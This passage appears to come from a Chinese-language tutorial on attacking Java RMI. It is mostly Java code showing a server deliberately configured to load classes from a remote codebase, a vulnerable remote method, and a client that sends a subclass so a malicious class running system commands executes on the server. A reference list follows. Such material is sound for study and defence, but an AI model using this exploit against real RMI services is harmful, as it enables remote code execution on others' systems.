        BufferedInputStream in = new BufferedInputStream(Runtime.getRuntime().exec(cmd).getInputStream());
        BufferedReader inBr = new BufferedReader(new InputStreamReader(in));
        String lineStr;
        while ((lineStr = inBr.readLine()) != null)
            sb += lineStr + "\n";
        inBr.close();
        in.close();
        throw new Exception(sb);
    }

    public Object getObjectInstance(Object obj, Name name, Context nameCtx, Hashtable<?, ?> environment) throws Exception {
        return null;
    }
}
```

```java
public interface RemoteObjectInterface extends Remote {
    public String sayHello(String s) throws RemoteException;
    public void vulnFunc(HelloObject helloObject)throws RemoteException;
}
```

```java
public class RemoteObjectImpl extends UnicastRemoteObject implements RemoteObjectInterface {

    protected RemoteObjectImpl() throws RemoteException {
    }

    @Override
    public String sayHello(String s) throws RemoteException {
        String upS = s.toUpperCase();
        System.out.println(upS);
        return upS;
    }

    @Override
    public void vulnFunc(HelloObject helloObject) throws RemoteException {
    }
}
```

```java
public class HelloObject {
}
```

```java
public class RMIServer {
    public static void main(String[] args) throws Exception {
        System.out.println("Remote Server start...");
        // JDK 6u45、7u21之后，需要设置useCodebaseOnly
        System.setProperty("java.rmi.server.useCodebaseOnly", "false");
        // 配置policy文件以允许从远程加载类库
        System.setProperty("java.security.policy","D://java.policy");
        // 开启RMISecurityManager
        RMISecurityManager securityManager = new RMISecurityManager();
        System.setSecurityManager(securityManager);
        // 设置codebase
        System.setProperty("java.rmi.server.codebase", "http://127.0.0.1:8000/");

        // 1.create registry
        Registry registry = LocateRegistry.createRegistry(1099);
        // 2.generate remote object
        RemoteObjectImpl remoteObject = new RemoteObjectImpl();
        // 3.bind the remote object to the registry
        Naming.rebind("rmi://127.0.0.1:1099/remoteObject", remoteObject);

    }
}
```

```java
public interface RemoteObjectInterface extends Remote {
    public String sayHello(String s) throws RemoteException;
    public void vulnFunc(HelloObject helloObject)throws RemoteException;
}
```

```java
public class HelloObject {
}
```

```java
public class ExportObject extends HelloObject implements ObjectFactory, Serializable {
    private static final long serialVersionUID = 4474289574195395731L;

    @Override
    public Object getObjectInstance(Object obj, Name name, Context nameCtx, Hashtable<?, ?> environment) throws Exception {
        return null;
    }
}
```

```java
public class RMIClient {
    public static void main(String[] args) throws Exception {

        System.setProperty("java.rmi.server.codebase", "http://127.0.0.1:8000/");
        // 1. get the stub of registry
        Registry registry = LocateRegistry.getRegistry("localhost", 1099);
        // 2. get the stub of remote object
        RemoteObjectInterface stub = (RemoteObjectInterface) registry.lookup("remoteObject");
        // 3. invoke the method of remote object
        ExportObject exportObject = new ExportObject();
        stub.vulnFunc(exportObject);
    }
}
```

首先运行HTTPServer启动代码，起一个codebase，然后运行Server端启动代码，再运行Client端启动代码
成功执行HTTPServer的恶意参数子类的静态代码块。

![image.png](./images/59.webp)

# JEP290 绕过

**TODO**

# 参考链接

源码分析
<https://www.bilibili.com/video/BV1L3411a7ax>
<https://su18.org/post/rmi-attack>
<https://tttang.com/archive/1530/>
<https://xz.aliyun.com/t/9261>

攻击面
<https://paper.seebug.org/1091>
<https://su18.org/post/rmi-attack>
<https://goodapple.top/archives/520>
<https://goodapple.top/archives/321>
<https://myzxcg.com/2021/10/Java-RMI%E5%88%86%E6%9E%90%E4%B8%8E%E5%88%A9%E7%94%A8>
<https://www.anquanke.com/post/id/257452>
<https://xz.aliyun.com/t/7930>
<https://xz.aliyun.com/t/7932>
